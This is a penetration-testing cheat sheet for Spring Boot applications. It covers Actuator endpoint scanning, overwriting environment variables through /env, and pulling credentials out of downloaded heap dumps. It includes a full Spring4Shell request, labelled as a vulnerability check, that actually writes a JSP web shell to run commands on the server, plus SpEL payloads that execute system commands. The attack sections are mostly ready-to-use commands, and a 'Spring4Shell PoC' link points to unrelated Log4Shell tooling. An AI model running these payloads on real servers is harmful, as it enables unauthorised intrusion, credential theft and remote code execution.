# 🌱 Spring Boot Security Testing

## Overview

Spring Boot applications often expose sensitive management endpoints via Spring Actuator, and may be vulnerable to well-known CVEs like Spring4Shell (CVE-2022-22965) and SpEL injection.

---

## Spring Actuator Endpoints

```bash
# Default path (Spring Boot 1.x)
/actuator
/env
/health
/info
/metrics
/trace
/dump
/mappings
/beans
/autoconfig
/configprops
/loggers
/heapdump

# Spring Boot 2.x (base path changed)
/actuator/env
/actuator/health
/actuator/info
/actuator/metrics
/actuator/loggers
/actuator/heapdump       # Full JVM heap dump!
/actuator/httptrace
/actuator/mappings       # All URL mappings in the app
```

```bash
# Quick scan
for ep in env health info metrics trace mappings beans heapdump; do
  status=$(curl -o /dev/null -sw "%{http_code}" http://target.com/actuator/$ep)
  echo "$ep → $status"
done
```

---

## Spring Actuator Exploitation

### /env endpoint (Read + Write environment variables)

```bash
# Read environment (may contain passwords/secrets)
curl http://target.com/actuator/env

# Write env variable (Spring Boot <2.4 without security)
curl -X POST http://target.com/actuator/env \
  -H "Content-Type: application/json" \
  -d '{"name":"spring.datasource.password","value":"ATTACKER_CONTROLLED"}'
```

### /heapdump → Credential Extraction

```bash
# Download the heap dump
curl http://target.com/actuator/heapdump -o heap.hprof

# Analyze with Eclipse Memory Analyzer (MAT)
# Or use jhat
jhat heap.hprof

# Search for credentials in raw dump
strings heap.hprof | grep -E "(password|secret|token|key)" | head -50
```

---

## Spring4Shell (CVE-2022-22965)

Affects Spring MVC / WebFlux on JDK 9+ with Tomcat.

```bash
# Check if vulnerable
curl -X POST http://target.com/path \
  -d "class.module.classLoader.resources.context.parent.pipeline.first.pattern=%25%7Bc2%7Di%20if(%22j%22.equals(request.getParameter(%22pwd%22)))%7B%20java.io.InputStream%20in%20%3D%20Runtime.getRuntime().exec(request.getParameter(%22cmd%22)).getInputStream()%3B%20int%20a%20%3D%20-1%3B%20byte%5B%5D%20b%20%3D%20new%20byte%5B2048%5D%3B%20while((a%3Din.read(b))!%3D-1)%7B%20out.println(new%20String(b))%3B%20%7D%20%7D%20%25%7Bsuffix%7Di&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT&class.module.classLoader.resources.context.parent.pipeline.first.prefix=tomcatwar&class.module.classLoader.resources.context.parent.pipeline.first.fileDateFormat="

# Nuclei template
nuclei -u http://target.com -t cves/2022/CVE-2022-22965.yaml
```

---

## SpEL Injection

Spring Expression Language injection via `@Value` or input fields:

```
#{7*7}                           → 49 (detect)
#{T(java.lang.Runtime).getRuntime().exec('id')}  → RCE
#{new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec('id').getInputStream()).next()}
```

---

## Common CVEs

| CVE | Description |
|---|---|
| CVE-2022-22965 | Spring4Shell – RCE on Spring MVC/WebFlux |
| CVE-2022-22950 | Spring Framework DoS |
| CVE-2021-22060 | Spring Framework XXE |
| CVE-2018-1270 | Spring Messaging RCE via STOMP |
| CVE-2017-8046 | Spring Data Rest PATCH RCE |

---

## Checklist

- [ ] Check all Actuator endpoints (both `/` and `/actuator/` base paths)
- [ ] Download and analyze `/heapdump` for credentials
- [ ] Check `/env` for exposed properties with secrets
- [ ] Test for Spring4Shell (CVE-2022-22965)
- [ ] Test input fields for SpEL injection (`#{7*7}`)
- [ ] Run nuclei against Spring-specific templates
- [ ] Check `/actuator/mappings` for undocumented routes

---

## References

- [Spring4Shell PoC](https://github.com/lunasec-io/lunasec/tree/master/tools/log4shell-tools)
- [HackTricks - Spring Boot](https://book.hacktricks.xyz/network-services-pentesting/pentesting-web/spring-actuators)
- [PayloadsAllTheThings - Spring Boot](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Spring%20Boot%20Actuators)
